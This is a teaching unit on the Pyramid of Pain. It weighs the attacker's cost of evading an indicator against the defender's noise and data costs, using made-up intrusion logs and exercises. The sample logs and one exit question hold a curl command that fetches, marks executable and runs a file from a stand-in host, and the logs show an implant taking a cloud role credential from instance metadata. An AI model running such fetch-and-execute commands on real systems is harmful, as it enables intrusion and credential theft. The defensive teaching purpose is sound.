## The Pyramid of Pain as a Trade-off

### Advance Organizer

You can already match an **indicator of compromise** (a specific value that points to an intrusion) against logs. You also saw why that can fail: the attacker changes the value. This unit answers the next question: **which values are worth matching, and what does each one cost?**

- **From ch05.it01:** a blocklist of yesterday's hashes and addresses misses an attacker who has since replaced them.
- **From ch04.it07:** a *tactic* is the attacker's goal, a *technique* is the method, and a *procedure* is the exact way the method was carried out.

The model for comparing indicators is David Bianco's **Pyramid of Pain** (2013). This unit treats it as a trade-off with two sides: what a match costs the attacker to escape, and what it costs you to run.

> [!question] Entry Prediction  
> An attacker's program is running on your web server. You can write one of three matches:
>
> 1. The program file's hash
> 2. The IP address it connects to
> 3. "The web application process started a command shell"
>
> Next week the attacker rebuilds the program and moves to a new server. **Which match still works? Which one is most likely to be right when it fires today?** Commit to both answers before reading on.

> [!check]- Answer & Why  
> **Match 3** is the one likely to still work, because neither rebuilding the program nor renting a new server changes how the attacker got a shell.
>
> **Match 1** is likely to be right most often today. An exact hash identifies one exact file, while web applications sometimes start shells for legitimate reasons.
>
> The match that lasts longest and the match that is most often right can be different matches. That tension is the subject of this unit.

---

### Intuition to Formalism (Concreteness Fading)

#### Stage 1: The raw records

All names and addresses below are made up. Records are trimmed, times are in UTC, and hex-encoded fields are already decoded.

```text
# Host web-07: Linux audit and eBPF sensor
02:14:07.112 execve  pid=4121 ppid=903(java) uid=33 exe=/usr/bin/dash
             argv="sh -c curl -so /tmp/.cache/kworkerd https://cdn-sync.example.net/a;
                   chmod +x /tmp/.cache/kworkerd; /tmp/.cache/kworkerd"
02:14:09.840 execve  pid=4125 ppid=4121 uid=33 exe=/tmp/.cache/kworkerd sha256=9f2c…e1
02:16:30.004 connect pid=4125 dst=169.254.169.254:80

# DNS resolver and outbound (egress) flow records
02:14:07.301 dns   src=10.0.4.7 query=cdn-sync.example.net type=A answer=203.0.113.47
02:14:07.355 flow  10.0.4.7 -> 203.0.113.47:443 sni=cdn-sync.example.net down=1.8MB
02:14:10.015 flow  10.0.4.7 -> 203.0.113.47:443 sni=cdn-sync.example.net up=2KB down=1KB
             (repeats: median gap 60 s, jitter 2 s)

# Cloud API audit log
02:19:44 GetCallerIdentity role=web-app-role session=i-0abc123 key=ASIA…7Q
         src=198.51.100.23 userAgent="kx-collect/0.3"
02:20:02 ListBuckets       key=ASIA…7Q src=198.51.100.23
02:21:15 AssumeRole        key=ASIA…7Q target=backup-admin issuedKey=ASIA…M2
```

A **User-Agent** is the name that client software reports about itself. Like `comm` and `argv`, the sender can set it to anything.

#### Stage 2: The same evidence as a picture

```mermaid
flowchart TD
    A["java web application, PID 903"] -->|starts| B["sh -c ..., PID 4121"]
    B -->|starts| C["/tmp/.cache/kworkerd, PID 4125"]
    C -->|"TLS about every 60 s"| D["203.0.113.47<br/>cdn-sync.example.net"]
    C -->|connects to| E["instance metadata service"]
    E -.->|"inferred: role credential copied out"| F["cloud calls from 198.51.100.23"]
    F -->|AssumeRole| G["backup-admin session"]
```

The dotted line is an inference. The connect event shows that the program reached the metadata service, not what it read. The cloud record's session name is this instance's ID, yet the calls come from an outside address.

Now sort the indicators by **what the attacker would have to do to stop matching**.

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 720 390" width="100%" role="img" font-family="sans-serif" font-size="13">  
<title>Pyramid of Pain (svg_diagram)</title>  
<text x="20" y="20" fill="currentColor" font-weight="bold">Pyramid of Pain (svg_diagram)</text>  
<polygon points="230,35 30,335 430,335" fill="none" stroke="currentColor" stroke-width="1.5" />  
<path d="M196.7 85H263.3 M163.3 135H296.7 M130 185H330 M96.7 235H363.3 M63.3 285H396.7" stroke="currentColor" fill="none" />  
<g fill="currentColor" text-anchor="middle">  
<text x="230" y="74">TTPs</text>  
<text x="230" y="115">Tools</text>  
<text x="230" y="165">Artifacts</text>  
<text x="230" y="215">Domain names</text>  
<text x="230" y="265">IP addresses</text>  
<text x="230" y="315">Hash values</text>  
</g>  
<g fill="currentColor">  
<text x="445" y="65">Tough: role key used off the host</text>  
<text x="445" y="115">Challenging: the implant program</text>  
<text x="445" y="165">Annoying: /tmp/.cache/kworkerd</text>  
<text x="445" y="215">Simple: cdn-sync.example.net</text>  
<text x="445" y="265">Easy: 203.0.113.47</text>  
<text x="445" y="315">Trivial: hash 9f2c…e1</text>  
<text x="30" y="370">Higher level = the attacker pays more to change it</text>  
</g>  
</svg>

**TTPs** means tactics, techniques, and procedures: how the attacker operates. A **tool** is the program the attacker relies on. An **artifact** is a trace that the tool or its operator leaves on a host or network, such as a file path or a User-Agent. The words "Trivial" through "Tough" are Bianco's labels.

#### Stage 3: Both sides of the price

**Attacker cost to change** is the work needed to make your match stop firing while still reaching the goal. **Defender cost** has two parts: *noise* (false positives someone must investigate) and *data* (the logs you must collect, parse, store, and join).

| Indicator | Level | To escape, the attacker must | You need | What drives your noise |
| --- | --- | --- | --- | --- |
| Hash `9f2c…e1` | Hash | Add a byte to the file or rebuild it | A sensor that hashes executed files (plain `execve` audit records do not) | Very little: it names one file |
| `203.0.113.47` | IP | Use another server or address | Flow records | Whether others share the address |
| `cdn-sync.example.net` | Domain | Set up another name and point the program at it | DNS logs or SNI | Whether legitimate users share the name |
| `/tmp/.cache/kworkerd`, `kx-collect/0.3` | Artifact | Edit a script or the tool's settings | Process paths, cloud User-Agent field | How common the value is |
| The implant, recognized by traits that survive rebuilding (for example, its message format) | Tool | Write or adopt a different program | File contents or detailed traffic traits | How distinctive the traits are |
| Instance role credential used off the instance | TTP | Change how they operate, such as doing all cloud work from the host | Cloud identity fields joined to each instance's known addresses | Legitimate network paths you have not listed |

**The abstract rule:**

> The pyramid level estimates the **attacker's** cost to change. It does not tell you **your** noise or data cost. Those you must count. Choose a match by weighing all of them against what you need it for.

#### Worked Example: the domain

**Goal:** decide whether to match `cdn-sync.example.net`.

1. **Name what is matched.** A DNS query name or SNI value equal to this string. *Why:* the level depends on the thing matched, not on the incident around it. This one is a domain name.
2. **Price the attacker's escape.** They need another name, and the running program must learn it. *Why it sits above an IP:* if you block only the IP, they can repoint the name's DNS answer and leave the program untouched.
3. **Price your data.** You need resolver logs or SNI. *Why check both:* a program can connect by address with no DNS query, and it chooses its own SNI.
4. **Count the noise.** A search of 30 days of DNS logs shows two hosts querying the name: `web-07` and `web-11`. Investigation confirms both are compromised. *Why:* precision comes from counts, not from the level. Here it is 2 of 2, a very small sample.
5. **Decide.** Alert on it now, use it to search history, and set a review date. *Why:* it is cheap and useful today, but the attacker can replace it.

Step 4 also found something new. `web-11` first queried the name at 01:52, before anything on `web-07`. The timeline now starts earlier, and the investigation covers two hosts.

#### Faded Example: the User-Agent

> [!question] Complete steps 2 and 5
>
> 1. **Matched:** cloud records with `userAgent="kx-collect/0.3"` (an artifact).
> 2. **Attacker's escape:** ______
> 3. **Data:** the cloud API audit log you already collect.
> 4. **Count:** in 90 days it appears on 14 records, all from the stolen session.
> 5. **Decision, with one limit:** ______

> [!check]- Answer & Why  
> **Step 2:** change one self-reported string, possibly to imitate a common client. It is cheap if the tool exposes the setting, and needs a code edit otherwise.
>
> **Step 5:** use it now to find every action this tool took, including under other keys. **Its limit:** finding no records does not prove the attacker did nothing, since calls made with another client will not match.
>
> All 14 records being malicious shows high precision on this data. It says nothing about recall.

---

### First-Principles Mechanism & Misconceptions

#### Why cost rises as you climb

A low-level value is a **side effect of one particular build or setup**. The attacker can swap it without changing the plan. A high-level match describes **something the plan depends on**, so escaping it means reworking the plan.

"Costly to change" does not mean "impossible to change". An attacker could run code inside the Java process without ever starting a shell. That takes different attack code, which is more work than renaming a file.

The levels are estimates of effort, not measurements. [Inference] An attacker who automatically builds a fresh file and registers a fresh name for each victim pays almost nothing per change at those levels.

#### What your detection pipeline has to do

A *streaming* detection pipeline checks each record as it arrives. Higher-level matches often need it to remember more.

```python
# Cheap: one field in one record, one set lookup
if event.get("sha256") in bad_hashes:
    alert(event)

# Costlier: needs a lookup table that someone must keep current
# (for instance role sessions, the session name is the instance ID)
known = instance_addresses.get(event.get("session_name"))
if known is not None and event["source_ip"] not in known:
    alert(event)
```

If an instance is missing from `instance_addresses`, the second match stays silent. That is a coverage gap, and it is part of the data cost. Cloud logs also arrive with a delay, so this alert can be minutes behind the action.

#### Misconception 1: "Low indicators are useless"

> [!question] Predict  
> The attacker can change a hash in seconds. Is there any reason to match it?

> [!check]- Answer & Why  
> **Refute:** yes. "Can change" is not "has changed". During an active intrusion, the same file may be on other hosts right now.
>
> The attacker can also change tomorrow's hash, but not the hash already written in yesterday's records (unless they tamper with the logs). Old indicators work well for searching history.
>
> **Repair:** a low indicator is a **short-lived, cheap, specific** tool. Use it to find affected hosts and catch reuse. Do not count on it as lasting coverage.

The reverse mistake is to treat a hash or IP blocklist as durable detection. After one rebuild, the old hash match catches none of the new file.

#### Misconception 2: "Higher on the pyramid is automatically more precise"

> [!question] Predict  
> In one week, web server processes across your fleet started 50,000 child processes. The match "web server process starts a shell" fired 242 times. Two firings were the attacker (`web-07`, `web-11`). The rest were health checks and deployment scripts. What is its precision?

> [!check]- Answer & Why  
> **Refute:**
>
> $$
> \text{precision}=\frac{TP}{TP+FP}=\frac{2}{2+240}\approx 0.8\%
> $$
>
> The false positive rate looks small:
>
> $$
> \frac{240}{49{,}998}\approx 0.48\%
> $$
>
> Precision is still poor because malicious children are extremely rare (2 in 50,000). This is the base rate at work. There are 120 false alarms for every true one, and people who see that ratio tend to stop reading alerts carefully.
>
> **Repair:** this match is costly to escape **and** noisy here. Level and precision are separate properties. Measure precision on your own data.

#### Misconception 3: "Collecting more logs gives better detection"

> [!question] Predict  
> To reach higher levels, a teammate proposes auditing every system call on every host. What could go wrong?

> [!check]- Answer & Why  
> **Refute:** record volume grows enormously. Under load, events can be dropped, including the ones you wanted. Fields that are never parsed into your common event schema cannot be joined. Without counts of normal activity, you cannot tell whether a value is rare.
>
> **Repair:** start from the match you intend to run. Collect the fields it needs, parse them, check for loss, and count how often it fires on normal data.

#### Boundary: a match is not a response plan

> [!question] Predict  
> The hash matches on `web-07`. A teammate says, "Power it off now." Does that stop the attacker?

> [!check]- Answer & Why  
> **Not necessarily.** The cloud log shows the role credential being used from `198.51.100.23`. Powering off `web-07` does not revoke that temporary credential, or the `backup-admin` credential obtained with it. They can keep working until they expire or a policy denies them.
>
> Powering off also destroys live evidence, such as the running process and its memory. First establish what the attacker holds and where. Then choose containment steps that cover it and preserve evidence. Urgent damage can justify acting at once, but "kill the host" is not a safe automatic first step.

---

### Contrasting Cases

|  | Case A: the hash | Case B: role credential used off its instance | Case C: a shared hosting IP | Non-example: port 443 |
| --- | --- | --- | --- | --- |
| **Level** | Bottom | Top | Near bottom | Not a useful indicator |
| **Attacker's escape** | Trivial | Hard: must work differently | Easy | Nothing about this attack to escape |
| **Your data** | Hashing sensor | Identity fields plus an address table | Flow records | Flow records |
| **Your noise** | Very low | Depends on how complete the table is | High: many legitimate sites use the address | Overwhelming |
| **Verdict** | Use now, review soon | Keep as lasting coverage and tune | Use as a search lead, not a standalone alert | Do not alert on it |

- **A vs. B:** both can be worth running. They do different jobs.
- **A vs. C:** both are low on the pyramid, but only one is precise.
- **Non-example:** an attacker using a value does not make it an indicator. It has to help separate malicious activity from normal activity.

The level also depends on what a value really identifies. A JA4 fingerprint describes how a client sets up TLS. Many programs can share it, so it does not automatically identify the attacker's tool. [Inference] It usually behaves like a network artifact, unless you have shown that it is distinctive for one tool.

---

### Exit Check (Unassisted Production)

Answer each from memory before opening it.

> [!question] 1. Mechanism recall  
> Why does a domain name usually sit above an IP address? What two kinds of defender cost does the pyramid leave out?

> [!check]- Answer & Why  
> A domain can be repointed to a new IP without changing the program. Replacing the domain itself usually means setting up a new name **and** telling the program about it.
>
> The pyramid's levels do not measure **noise** or **data** cost. Both depend on your environment.

> [!question] 2. Discrimination  
> Match X is an IP address: 500 firings, 1 true. Match Y is off-instance credential use: 8 firings, 6 true. A colleague says, "These numbers prove higher levels are always more precise." Compute both precisions and respond.

> [!check]- Answer & Why  
> X is $1/500 = 0.2\%$. Y is $6/8 = 75\%$.
>
> Here the higher match is more precise, but that does not make it a law. The shell match was high-level with precision near 0.8%, and the hash match was low-level with every firing true. X is probably noisy because the address is shared, which is something to verify.

> [!question] 3. Novel transfer  
> A build server's long-term access key leaks. That user normally only uploads build files. You observe:
>
> - (a) calls from `192.0.2.88`
> - (b) User-Agent `syncer-x/2`
> - (c) the build user creating an access key for a different user
>
> Over 90 days, the match "any principal creates an access key for another user" fired 31 times, and 1 was this attacker. Place each indicator, argue both costs, and say what you would deploy.

> [!check]- Answer & Why  
> **(a) IP:** easy to change and cheap to match. Search all cloud records for it now. Check whether the address is shared before alerting on it alone.
>
> **(b) Artifact:** a self-reported string, cheap to change. Use it to find related actions. Silence proves nothing.
>
> **(c) TTP:** creating another user's key is cloud-side persistence. To avoid the match, the attacker needs a different way to keep access. The data is already in the cloud log.
>
> As written, (c) has precision $1/31 \approx 3.2\%$. Limiting it to build users, who never do this legitimately, would likely remove much of the noise. The price is missing the same action by other principals.
>
> **Deploy:** (a) and (b) now as short-lived searches and alerts, and (c) as lasting coverage with its limit written down. In this incident, also deal with the leaked key and any new key it created. Detection alone removes neither.

> [!question] 4. Spiral link  
> For `curl -so /tmp/.cache/kworkerd https://cdn-sync.example.net/a`, name the tactic, technique, and procedure. Where does a match on that exact string sit? Why would yesterday's-blocklist reasoning apply?

> [!check]- Answer & Why  
> **Tactic:** command and control. **Technique:** bringing a tool onto the host (ATT&CK calls it Ingress Tool Transfer, T1105). **Procedure:** this exact `curl` command, path, and address.
>
> An exact-string match **behaves like a low-level or artifact match**, even though it describes a procedure. Changing the path or name defeats it, just as rotation defeats a blocklist. Matching the method more broadly costs the attacker more to escape, but it also catches legitimate downloads, so you must count the noise.

---

### Retention Anchors

**Primitives**

- **Pyramid, bottom to top:** hashes, IP addresses, domain names, artifacts, tools, TTPs.
- **Attacker cost to change:** the work needed to escape your match and still reach the goal.
- **Defender cost:** noise plus data.

**Causal edges**

- Match depends on a swappable detail → cheap escape → short useful life.
- Match depends on how the attacker operates → costly escape → longer useful life.
- Rare attacks plus even a small false positive rate → possibly very poor precision.
- Value already recorded in intact logs → still searchable after the attacker rotates it.

**Refuted misconceptions**

- "Low indicators are useless." They are valuable for finding affected hosts and searching history.
- "Higher means more precise." Count it.
- "A hash or IP blocklist is durable." The attacker can replace the values.
- "More logs means better detection." Only usable, sufficiently complete data helps.
- "Kill the host first." Stolen credentials may outlive the host.

**Next:** finding the behavior the attacker cannot skip.
